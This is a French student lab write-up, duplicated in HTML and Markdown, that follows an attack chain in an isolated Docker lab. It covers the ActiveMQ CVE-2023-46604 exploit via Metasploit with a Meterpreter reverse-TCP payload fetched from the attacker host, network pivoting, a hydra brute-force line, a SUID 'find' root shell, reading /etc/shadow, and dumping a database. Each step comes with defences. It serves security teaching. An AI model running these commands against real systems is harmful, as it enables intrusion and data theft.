<html>
<body>
Auteur : Kylian Mostin-Vanderplanck    

<h2>Contexte et cadre</h2>
<p>Toutes les actions décrites ci-dessous ont été menées <strong>uniquement</strong> dans le labo fourni (conteneurs Docker, deux réseaux privés <code>172.23.0.0/24</code> et <code>172.24.0.0/24</code>, aucun accès ni identifiant réel). Rejouer ces techniques sur un réseau réel sans accord explicite est une infraction pénale.</p>
<p>Fil conducteur du TP : <strong>jusqu'où un attaquant peut-il aller avec le premier serveur compromis, et où aurait-on pu l'arrêter ?</strong></p>
<h2>Topologie du labo</h2>
<ul>
<li><strong>Réseau exposé</strong> (<code>172.23.0.0/24</code>) : poste d'attaque (conteneur <code>tp6-attack</code>, <code>172.23.0.2</code>) + service <strong>ActiveMQ</strong> (<code>172.23.0.10</code>), seul service joignable depuis l'extérieur.</li>
<li><strong>Réseau interne</strong> (<code>172.24.0.0/24</code>), injoignable directement depuis le poste d'attaque :
<ul>
<li><code>172.24.0.3</code> : serveur interne (SSH)</li>
<li><code>172.24.0.4</code> : portail web (port 80)</li>
<li><code>172.24.0.5</code> : base de données (port 3306)</li>
<li><code>172.24.0.6</code> : service de flag (port 8080)</li>
</ul></li>
<li>Le service ActiveMQ a une patte sur les deux réseaux (<em>dual-homed</em>) : une fois compromis, il sert de pivot vers l'interne.</li>
</ul>
<hr>
<h2>Mission 0 — Identifier le service exposé et sa version</h2>
<p><strong>Objectif :</strong> reconnaissance, identification de la CVE.</p>
<h3>Étapes réalisées</h3>
<ol>
<li>Scan ciblé depuis le conteneur d'attaque (le port n'étant pas dans le top 1000, un scan par défaut ne le révèle pas) :
<pre><code class="language-bash">nmap -sV -p 61616 172.23.0.10
</code></pre></li>
<li>Ouverture de la console d'administration (<code>http://localhost:28161/</code>, <code>admin</code>/<code>admin</code>) → <em>Manage ActiveMQ broker</em> → confirmation de la version du broker.</li>
<li>Recherche de la CVE correspondante dans le catalogue <strong>KEV</strong> de la CISA et dans la fiche <strong>NVD</strong> : relevé du score CVSS et de l'usage documenté par des groupes ransomware.</li>
<li>Confirmation côté Metasploit : <code>search activemq</code> liste le module portant le numéro de la CVE dans son nom.</li>
</ol>
<h3>Résultat</h3>
<p>Identification du service <strong>Apache ActiveMQ 5.17.3</strong>, vulnérable à <strong>CVE-2023-46604</strong>, référencée au catalogue KEV de la CISA (score CVSS critique, exploitée activement, notamment par des opérateurs de ransomware).</p>
<h3>Constat</h3>
<p>Un scan de ports par défaut (top 1000) ne détecte ni la console d'admin (8161) ni le protocole OpenWire (61616) : il faut cibler explicitement ces ports pour les voir — ce qu'un attaquant motivé fait systématiquement.</p>
<hr>
<h2>Mission 1 — Obtenir une session sur le service exposé (RCE)</h2>
<p><strong>Catégorie :</strong> désérialisation non sécurisée → exécution de code à distance.</p>
<h3>Principe</h3>
<p>ActiveMQ désérialise un objet fourni par le client sur le protocole OpenWire (61616). Une classe de la bibliothèque Spring permet, lors de cette désérialisation, de faire charger à la cible un fichier XML distant — ce XML instancie en réalité un bean arbitraire (ex. <code>ProcessBuilder</code>) et exécute une commande.</p>
<h3>Étapes réalisées</h3>
<ol>
<li>Dans <code>msfconsole</code>, sélection du module correspondant à CVE-2023-46604, configuration de la cible (<code>RHOSTS 172.23.0.10</code>) et vérification (<code>check</code>).</li>
<li>Sélection de la cible <strong>Linux</strong> et du payload <code>cmd/linux/http/x64/meterpreter/reverse_tcp</code> (le payload direct <code>linux/x64/meterpreter/reverse_tcp</code> est refusé — le vecteur nécessite un stager qui télécharge la suite Meterpreter en HTTP).</li>
<li>Configuration de <code>FETCH_SRVHOST</code> et <code>FETCH_SRVPORT</code> avec l'adresse du conteneur d'attaque dans le réseau exposé (<code>172.23.0.2</code>, vérifiable avec <code>ip -4 a</code>).</li>
<li>Lancement de <code>exploit</code>, obtention d'une session Meterpreter.</li>
<li>Vérification : <code>getuid</code> → <code>root</code>, <code>sysinfo</code> pour confirmer la machine.</li>
</ol>
<h3>Résultat</h3>
<p>Session Meterpreter ouverte sur le service ActiveMQ, avec des privilèges <strong>root</strong> d'emblée (service lancé en root dans le conteneur cible).</p>
<h3>Défense</h3>
<p>Patch management rigoureux (version corrigée du broker), non-exposition du port 61616 à des réseaux non fiables, WAF/reverse proxy en amont filtrant les flux OpenWire suspects.</p>
<hr>
<h2>Mission 2 — Router et scanner le réseau interne (pivot)</h2>
<p><strong>Objectif :</strong> utiliser la machine compromise, <em>dual-homed</em>, comme passerelle vers le réseau interne autrement injoignable.</p>
<h3>Étapes réalisées</h3>
<ol>
<li>Vérification depuis le conteneur d'attaque que <code>172.24.0.5</code> ne répond pas (absence de route directe) :
<pre><code class="language-bash">ping -c1 172.24.0.5   # timeout
</code></pre></li>
<li>Dans Metasploit, ajout d'une route vers le réseau interne via la session Meterpreter :
<pre><code>run autoroute -s 172.24.0.0/24
</code></pre></li>
<li>Scan, <strong>via la session</strong> (module <code>auxiliary/scanner/portscan/tcp</code>), de la plage <code>172.24.0.4</code>–<code>172.24.0.6</code>.</li>
</ol>
<h3>Résultat</h3>
<p>Le scan lancé <strong>depuis Metasploit</strong> (à travers la session) révèle les ports <strong>80, 3306 et 8080</strong> ouverts sur l'interne, alors qu'un scan direct depuis un autre terminal du conteneur (hors session) continue d'échouer — preuve que seul le trafic routé par la session Meterpreter traverse la frontière réseau.</p>
<h3>Constat</h3>
<p>Le service exposé, en ayant une interface sur les deux réseaux (<em>dual-homed</em>) et en l'absence de filtrage, devient un point de pivot complet une fois compromis : toute la segmentation censée protéger l'interne est contournée par la machine elle-même, pas par un contournement du pare-feu.</p>
<hr>
<h2>Mission 3 — Entrer sur le serveur interne et énumérer les droits</h2>
<h3>Étapes réalisées</h3>
<ol>
<li>Connexion SSH vers <code>172.24.0.3</code> (atteint via la route posée en mission 2) avec le module <code>auxiliary/scanner/ssh/ssh_login</code> et les identifiants fournis (<code>jump</code> / <code>jump3r!</code>) — <code>RHOSTS</code> ciblant l'adresse interne, accessible uniquement grâce à la route.</li>
<li>Sur le shell obtenu : <code>id</code>, <code>hostname</code>, consultation des comptes locaux (<code>/etc/passwd</code>).</li>
<li>Recherche des binaires SUID :
<pre><code class="language-bash">find / -perm -4000 2&gt;/dev/null
</code></pre></li>
<li>Repérage, dans la liste, d'un binaire qui n'a rien à faire avec le bit SUID activé : <strong><code>find</code></strong>.</li>
</ol>
<h3>Résultat</h3>
<p>Shell utilisateur <code>jump</code> obtenu sur le serveur interne, avec identification du binaire SUID anormal (<code>find</code>, appartenant à root).</p>
<h3>Remarque</h3>
<p>Les identifiants utilisés sont volontairement fournis (scénario : vol de creds en amont — fuite, phishing). Le mot de passe est en outre faible, ce qui en ferait une cible facile pour une attaque par force brute (<code>hydra -l jump -P &lt;wordlist&gt; ssh://172.24.0.3</code>).</p>
<hr>
<h2>Mission 4 — Monter root via le SUID, puis lire la base de données</h2>
<h3>Principe</h3>
<p><code>find</code>, lancé avec le bit SUID et appartenant à root, s'exécute avec l'<code>euid</code> de son propriétaire (root). Son option <code>-exec</code> permet de lancer un autre programme, qui hérite de cet <code>euid</code> si son interpréteur accepte le mode privilégié — c'est la technique documentée sur <strong>GTFOBins</strong>, entrée <em>find</em>, section <em>SUID</em>.</p>
<h3>Étapes réalisées</h3>
<ol>
<li>Depuis le shell SSH, exploitation du SUID pour obtenir un shell privilégié (option <code>-p</code> pour conserver les privilèges) :
<pre><code class="language-bash">find . -exec /bin/sh -p \; -quit
</code></pre></li>
<li>Vérification : <code>id</code> → <code>euid=0(root)</code>.</li>
<li>Preuve de lecture root : extraction d'une ligne de <code>/etc/shadow</code>.</li>
<li>Retour à Metasploit (<code>background</code>, puis <code>y</code> pour confirmer l'arrière-plan de la session).</li>
<li>Interrogation de la base de données interne (<code>172.24.0.5</code>, <code>root</code>/<code>int3rnal</code>) via le module <code>auxiliary/admin/mysql/mysql_sql</code> :
<pre><code>use auxiliary/admin/mysql/mysql_sql
set RHOSTS 172.24.0.5
set USERNAME root
set PASSWORD int3rnal
set SQL select * from corpdb.secrets
run
</code></pre></li>
</ol>
<h3>Résultat</h3>
<p>Élévation de privilège réussie (<code>root</code> sur le serveur interne) et extraction en clair du contenu de la table <code>corpdb.secrets</code>.</p>
<h3>Défense</h3>
<p><em>Least privilege</em> : aucun binaire générique (<code>find</code>, <code>vim</code>, <code>python</code>, etc.) ne devrait porter le bit SUID sauf nécessité documentée. Audit régulier des SUID (<code>find / -perm -4000</code>), retrait systématique du bit sur les binaires non indispensables, et activation de <code>no_new_privs</code> là où c'est possible pour empêcher l'élévation via <code>exec</code>.</p>
<hr>
<h2>Mission 5 — Récupérer le flag du service interne</h2>
<h3>Étapes réalisées</h3>
<p>Depuis le shell <strong>root</strong> du serveur interne, ouverture d'une connexion brute vers le service de flag, sans client HTTP dédié, via les descripteurs de fichiers bash :</p>
<pre><code class="language-bash">exec 3&lt;&gt;/dev/tcp/172.24.0.6/8080
cat &lt;&amp;3
</code></pre>
<h3>Résultat</h3>
<p>Le service <code>172.24.0.6:8080</code>, injoignable depuis le poste d'attaque mais accessible depuis le serveur interne, répond et affiche le flag.</p>
<h3>Constat</h3>
<p>Ce service n'exige aucune authentification : la segmentation réseau en était la seule protection. Une fois l'intérieur atteint, plus aucun contrôle ne s'oppose à l'accès.</p>
<hr>
<h2>Mission 6 — Défense de chaque étape</h2>

Marche | Parade | Risque résiduel
-- | -- | --
Service exposé (RCE ActiveMQ) | Patch management (mise à jour vers une version corrigée), suppression de l'exposition du port OpenWire à des réseaux non fiables, WAF/IPS en amont | Un 0-day ou un retard de patch reste possible ; le WAF peut être contourné par une variante du payload
Pivot (dual-homed) | Network segmentation stricte, règles de filtrage deny by default entre zones, bastion dédié pour toute communication inter-zones | Une mauvaise règle de pare-feu ou un service legacy dual-homed oublié recrée le même chemin
SSH interne (creds faibles) | Politique de mots de passe forts, MFA, restriction par IP source, fail2ban / verrouillage après échecs | Le vol de creds en amont (phishing, fuite) contourne la force du mot de passe lui-même
Escalade SUID | Least privilege (retrait des bits SUID superflus), audit régulier, no_new_privs | Un nouveau binaire SUID mal configuré (mise à jour, script d'install) peut réintroduire la faille


<h3>À retenir</h3>
<p>Le fil conducteur du TP : <strong>un service exposé compromis n'est jamais un point final, mais un point de départ</strong>. Dès qu'une machine a un pied sur plusieurs réseaux, sa compromission efface la segmentation censée les séparer. Chaque étape suivante (SSH faible, SUID mal configuré, service interne sans authentification) n'a été possible que parce que le principe de <strong>défense en profondeur</strong> manquait à au moins un endroit : patcher le service exposé, segmenter réellement le réseau, durcir l'authentification interne, et appliquer le moindre privilège sur chaque binaire sensible.</p>
<hr>
<p><em>TP réalisé dans le cadre du cours de Sécurité de l'informatique — labo Docker à deux réseaux isolés, aucune machine ni identifiant réel.</em></p></body></html><!--EndFragment-->
</body>
</html># TP6 · Exploitation, post-exploitation — entrer, pivoter, monter root

> Audit réalisé en local, dans un labo Docker isolé (deux réseaux, aucune sortie vers l'extérieur, cibles fictives) fourni dans le cadre du cours. Objectif : suivre la chaîne complète d'un attaquant — **exploitation d'un service exposé (RCE) → pivot vers un réseau interne → élévation de privilège locale (SUID) → exfiltration de données**, puis documenter la défense de chaque étape.

## Sommaire

- [[Contexte et cadre](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#contexte-et-cadre)](#contexte-et-cadre)
- [[Topologie du labo](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#topologie-du-labo)](#topologie-du-labo)
- [[Mission 0 — Identifier le service exposé et sa version](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#mission-0--identifier-le-service-expos%C3%A9-et-sa-version)](#mission-0--identifier-le-service-exposé-et-sa-version)
- [[Mission 1 — Obtenir une session sur le service exposé (RCE)](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#mission-1--obtenir-une-session-sur-le-service-expos%C3%A9-rce)](#mission-1--obtenir-une-session-sur-le-service-exposé-rce)
- [[Mission 2 — Router et scanner le réseau interne (pivot)](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#mission-2--router-et-scanner-le-r%C3%A9seau-interne-pivot)](#mission-2--router-et-scanner-le-réseau-interne-pivot)
- [[Mission 3 — Entrer sur le serveur interne et énumérer les droits](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#mission-3--entrer-sur-le-serveur-interne-et-%C3%A9num%C3%A9rer-les-droits)](#mission-3--entrer-sur-le-serveur-interne-et-énumérer-les-droits)
- [[Mission 4 — Monter root via le SUID, puis lire la base de données](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#mission-4--monter-root-via-le-suid-puis-lire-la-base-de-donn%C3%A9es)](#mission-4--monter-root-via-le-suid-puis-lire-la-base-de-données)
- [[Mission 5 — Récupérer le flag du service interne](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#mission-5--r%C3%A9cup%C3%A9rer-le-flag-du-service-interne)](#mission-5--récupérer-le-flag-du-service-interne)
- [[Mission 6 — Défense de chaque étape](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#mission-6--d%C3%A9fense-de-chaque-%C3%A9tape)](#mission-6--défense-de-chaque-étape)
- [[Bonus compétition — Portail et annuaire via proxy SOCKS](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#bonus-comp%C3%A9tition--portail-et-annuaire-via-proxy-socks)](#bonus-compétition--portail-et-annuaire-via-proxy-socks)
- [[Bonus — Passer un scanner de vulnérabilités (nuclei)](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#bonus--passer-un-scanner-de-vuln%C3%A9rabilit%C3%A9s-nuclei)](#bonus--passer-un-scanner-de-vulnérabilités-nuclei)
- [[Tableau de synthèse des défenses](https://claude.ai/chat/215e90e6-8427-43f7-8ad1-6b519af9fd3b#tableau-de-synth%C3%A8se-des-d%C3%A9fenses)](#tableau-de-synthèse-des-défenses)

## Contexte et cadre

Toutes les actions décrites ci-dessous ont été menées **uniquement** dans le labo fourni (conteneurs Docker, deux réseaux privés `172.23.0.0/24` et `172.24.0.0/24`, aucun accès ni identifiant réel). Rejouer ces techniques sur un réseau réel sans accord explicite est une infraction pénale.

Fil conducteur du TP : **jusqu'où un attaquant peut-il aller avec le premier serveur compromis, et où aurait-on pu l'arrêter ?**

## Topologie du labo

- **Réseau exposé** (`172.23.0.0/24`) : poste d'attaque (conteneur `tp6-attack`, `172.23.0.2`) + service **ActiveMQ** (`172.23.0.10`), seul service joignable depuis l'extérieur.
- **Réseau interne** (`172.24.0.0/24`), injoignable directement depuis le poste d'attaque :
  - `172.24.0.3` : serveur interne (SSH)
  - `172.24.0.4` : portail web (port 80)
  - `172.24.0.5` : base de données (port 3306)
  - `172.24.0.6` : service de flag (port 8080)
- Le service ActiveMQ a une patte sur les deux réseaux (*dual-homed*) : une fois compromis, il sert de pivot vers l'interne.

---

## Mission 0 — Identifier le service exposé et sa version

**Objectif :** reconnaissance, identification de la CVE.

### Étapes réalisées

1. Scan ciblé depuis le conteneur d'attaque (le port n'étant pas dans le top 1000, un scan par défaut ne le révèle pas) :
   ```bash
   nmap -sV -p 61616 172.23.0.10
   ```
2. Ouverture de la console d'administration (`http://localhost:28161/`, `admin`/`admin`) → *Manage ActiveMQ broker* → confirmation de la version du broker.
3. Recherche de la CVE correspondante dans le catalogue **KEV** de la CISA et dans la fiche **NVD** : relevé du score CVSS et de l'usage documenté par des groupes ransomware.
4. Confirmation côté Metasploit : `search activemq` liste le module portant le numéro de la CVE dans son nom.

### Résultat

Identification du service **Apache ActiveMQ 5.17.3**, vulnérable à **CVE-2023-46604**, référencée au catalogue KEV de la CISA (score CVSS critique, exploitée activement, notamment par des opérateurs de ransomware).

### Constat

Un scan de ports par défaut (top 1000) ne détecte ni la console d'admin (8161) ni le protocole OpenWire (61616) : il faut cibler explicitement ces ports pour les voir — ce qu'un attaquant motivé fait systématiquement.

---

## Mission 1 — Obtenir une session sur le service exposé (RCE)

**Catégorie :** désérialisation non sécurisée → exécution de code à distance.

### Principe

ActiveMQ désérialise un objet fourni par le client sur le protocole OpenWire (61616). Une classe de la bibliothèque Spring permet, lors de cette désérialisation, de faire charger à la cible un fichier XML distant — ce XML instancie en réalité un bean arbitraire (ex. `ProcessBuilder`) et exécute une commande.

### Étapes réalisées

1. Dans `msfconsole`, sélection du module correspondant à CVE-2023-46604, configuration de la cible (`RHOSTS 172.23.0.10`) et vérification (`check`).
2. Sélection de la cible **Linux** et du payload `cmd/linux/http/x64/meterpreter/reverse_tcp` (le payload direct `linux/x64/meterpreter/reverse_tcp` est refusé — le vecteur nécessite un stager qui télécharge la suite Meterpreter en HTTP).
3. Configuration de `FETCH_SRVHOST` et `FETCH_SRVPORT` avec l'adresse du conteneur d'attaque dans le réseau exposé (`172.23.0.2`, vérifiable avec `ip -4 a`).
4. Lancement de `exploit`, obtention d'une session Meterpreter.
5. Vérification : `getuid` → `root`, `sysinfo` pour confirmer la machine.

### Résultat

Session Meterpreter ouverte sur le service ActiveMQ, avec des privilèges **root** d'emblée (service lancé en root dans le conteneur cible).

### Défense

Patch management rigoureux (version corrigée du broker), non-exposition du port 61616 à des réseaux non fiables, WAF/reverse proxy en amont filtrant les flux OpenWire suspects.

---

## Mission 2 — Router et scanner le réseau interne (pivot)

**Objectif :** utiliser la machine compromise, *dual-homed*, comme passerelle vers le réseau interne autrement injoignable.

### Étapes réalisées

1. Vérification depuis le conteneur d'attaque que `172.24.0.5` ne répond pas (absence de route directe) :
   ```bash
   ping -c1 172.24.0.5   # timeout
   ```
2. Dans Metasploit, ajout d'une route vers le réseau interne via la session Meterpreter :
   ```
   run autoroute -s 172.24.0.0/24
   ```
3. Scan, **via la session** (module `auxiliary/scanner/portscan/tcp`), de la plage `172.24.0.4`–`172.24.0.6`.

### Résultat

Le scan lancé **depuis Metasploit** (à travers la session) révèle les ports **80, 3306 et 8080** ouverts sur l'interne, alors qu'un scan direct depuis un autre terminal du conteneur (hors session) continue d'échouer — preuve que seul le trafic routé par la session Meterpreter traverse la frontière réseau.

### Constat

Le service exposé, en ayant une interface sur les deux réseaux (*dual-homed*) et en l'absence de filtrage, devient un point de pivot complet une fois compromis : toute la segmentation censée protéger l'interne est contournée par la machine elle-même, pas par un contournement du pare-feu.

---

## Mission 3 — Entrer sur le serveur interne et énumérer les droits

### Étapes réalisées

1. Connexion SSH vers `172.24.0.3` (atteint via la route posée en mission 2) avec le module `auxiliary/scanner/ssh/ssh_login` et les identifiants fournis (`jump` / `jump3r!`) — `RHOSTS` ciblant l'adresse interne, accessible uniquement grâce à la route.
2. Sur le shell obtenu : `id`, `hostname`, consultation des comptes locaux (`/etc/passwd`).
3. Recherche des binaires SUID :
   ```bash
   find / -perm -4000 2>/dev/null
   ```
4. Repérage, dans la liste, d'un binaire qui n'a rien à faire avec le bit SUID activé : **`find`**.

### Résultat

Shell utilisateur `jump` obtenu sur le serveur interne, avec identification du binaire SUID anormal (`find`, appartenant à root).

### Remarque

Les identifiants utilisés sont volontairement fournis (scénario : vol de creds en amont — fuite, phishing). Le mot de passe est en outre faible, ce qui en ferait une cible facile pour une attaque par force brute (`hydra -l jump -P <wordlist> ssh://172.24.0.3`).

---

## Mission 4 — Monter root via le SUID, puis lire la base de données

### Principe

`find`, lancé avec le bit SUID et appartenant à root, s'exécute avec l'`euid` de son propriétaire (root). Son option `-exec` permet de lancer un autre programme, qui hérite de cet `euid` si son interpréteur accepte le mode privilégié — c'est la technique documentée sur **GTFOBins**, entrée *find*, section *SUID*.

### Étapes réalisées

1. Depuis le shell SSH, exploitation du SUID pour obtenir un shell privilégié (option `-p` pour conserver les privilèges) :
   ```bash
   find . -exec /bin/sh -p \; -quit
   ```
2. Vérification : `id` → `euid=0(root)`.
3. Preuve de lecture root : extraction d'une ligne de `/etc/shadow`.
4. Retour à Metasploit (`background`, puis `y` pour confirmer l'arrière-plan de la session).
5. Interrogation de la base de données interne (`172.24.0.5`, `root`/`int3rnal`) via le module `auxiliary/admin/mysql/mysql_sql` :
   ```
   use auxiliary/admin/mysql/mysql_sql
   set RHOSTS 172.24.0.5
   set USERNAME root
   set PASSWORD int3rnal
   set SQL select * from corpdb.secrets
   run
   ```

### Résultat

Élévation de privilège réussie (`root` sur le serveur interne) et extraction en clair du contenu de la table `corpdb.secrets`.

### Défense

*Least privilege* : aucun binaire générique (`find`, `vim`, `python`, etc.) ne devrait porter le bit SUID sauf nécessité documentée. Audit régulier des SUID (`find / -perm -4000`), retrait systématique du bit sur les binaires non indispensables, et activation de `no_new_privs` là où c'est possible pour empêcher l'élévation via `exec`.

---

## Mission 5 — Récupérer le flag du service interne

### Étapes réalisées

Depuis le shell **root** du serveur interne, ouverture d'une connexion brute vers le service de flag, sans client HTTP dédié, via les descripteurs de fichiers bash :
```bash
exec 3<>/dev/tcp/172.24.0.6/8080
cat <&3
```

### Résultat

Le service `172.24.0.6:8080`, injoignable depuis le poste d'attaque mais accessible depuis le serveur interne, répond et affiche le flag.

### Constat

Ce service n'exige aucune authentification : la segmentation réseau en était la seule protection. Une fois l'intérieur atteint, plus aucun contrôle ne s'oppose à l'accès.

---

## Mission 6 — Défense de chaque étape

| Marche | Parade | Risque résiduel |
|---|---|---|
| **Service exposé** (RCE ActiveMQ) | Patch management (mise à jour vers une version corrigée), suppression de l'exposition du port OpenWire à des réseaux non fiables, WAF/IPS en amont | Un 0-day ou un retard de patch reste possible ; le WAF peut être contourné par une variante du payload |
| **Pivot** (dual-homed) | Network segmentation stricte, règles de filtrage *deny by default* entre zones, bastion dédié pour toute communication inter-zones | Une mauvaise règle de pare-feu ou un service legacy dual-homed oublié recrée le même chemin |
| **SSH interne** (creds faibles) | Politique de mots de passe forts, MFA, restriction par IP source, fail2ban / verrouillage après échecs | Le vol de creds en amont (phishing, fuite) contourne la force du mot de passe lui-même |
| **Escalade SUID** | *Least privilege* (retrait des bits SUID superflus), audit régulier, `no_new_privs` | Un nouveau binaire SUID mal configuré (mise à jour, script d'install) peut réintroduire la faille |

---

## Bonus compétition — Portail et annuaire via proxy SOCKS

**Contrainte :** ne pas réutiliser la route de la mission 2 ; utiliser un proxy SOCKS Metasploit.

### Étapes réalisées

1. Démarrage d'un proxy SOCKS5 au travers de la session déjà pivotée :
   ```
   use auxiliary/server/socks_proxy
   set VERSION 5
   run -j
   ```
2. Depuis le conteneur d'attaque, requête HTTP vers le portail interne via ce proxy :
   ```bash
   curl --socks5-hostname 127.0.0.1:1080 http://172.24.0.4/
   ```

### Résultat

Récupération du titre de la page du portail et de la table des employés (trois enregistrements).

### Usages qu'un attaquant en ferait

- **Reconnaissance d'organigramme** : noms et rôles des employés pour cibler du spear-phishing ou de l'ingénierie sociale.
- **Déduction d'identifiants/extensions internes** (adresses e-mail, postes téléphoniques) pour des attaques ultérieures (password spraying, vishing, usurpation interne).

### Remarque

Le proxy SOCKS s'appuie entièrement sur la route déjà posée (mission 2) : aucun nouvel exploit n'est nécessaire, seule la méthode d'accès au trafic change (proxy applicatif plutôt que route réseau).

---

## Bonus — Passer un scanner de vulnérabilités (nuclei)

### Étapes réalisées

1. Installation de `nuclei` sur la VM (hors conteneur d'attaque) et mise à jour des templates.
2. Scan ciblé sur les deux ports pertinents (un scan à l'aveugle les rate, comme `nmap` en mission 0) :
   ```bash
   nuclei -u http://172.23.0.10:8161 -u tcp://172.23.0.10:61616
   ```

### Résultat

`nuclei` identifie la console d'administration ActiveMQ, sa version, et signale la présence de **CVE-2023-46604**.

### Ce que le scanner ne fait pas

Il **nomme la porte** (version vulnérable, CVE connue) mais ne produit ni session, ni pivot, ni élévation de privilège : l'exploitation, le routage et l'escalade root restent un travail manuel (ou un module dédié) — le scanner oriente, il ne compromet pas.

### Constat

La faille est référencée au KEV depuis 2023 : un défenseur lançant le même scan la verrait tout aussi bien. La question n'est donc pas la détectabilité, mais pourquoi le service tourne encore en version vulnérable (gestion de patch défaillante, service oublié, absence d'inventaire).

---

## Tableau de synthèse des défenses

| Attaque | Ce qui l'a permise | La défense (côté dev ou admin) |
|---|---|---|
| RCE ActiveMQ | Broker 5.17.3 exposé, désérialisation OpenWire non sécurisée | Patch management, non-exposition du port 61616, WAF en amont |
| Pivot vers l'interne | Machine compromise présente sur les deux réseaux, aucun filtrage | Network segmentation, deny par défaut entre zones, bastion dédié |
| SSH sur le serveur interne | Mot de passe faible, pas de MFA | Creds forts, MFA, restriction par IP, fail2ban |
| Escalade root | Bit SUID sur `find` | Least privilege, audit des SUID, `no_new_privs` quand c'est possible |

### À retenir

Le fil conducteur du TP : **un service exposé compromis n'est jamais un point final, mais un point de départ**. Dès qu'une machine a un pied sur plusieurs réseaux, sa compromission efface la segmentation censée les séparer. Chaque étape suivante (SSH faible, SUID mal configuré, service interne sans authentification) n'a été possible que parce que le principe de **défense en profondeur** manquait à au moins un endroit : patcher le service exposé, segmenter réellement le réseau, durcir l'authentification interne, et appliquer le moindre privilège sur chaque binaire sensible.
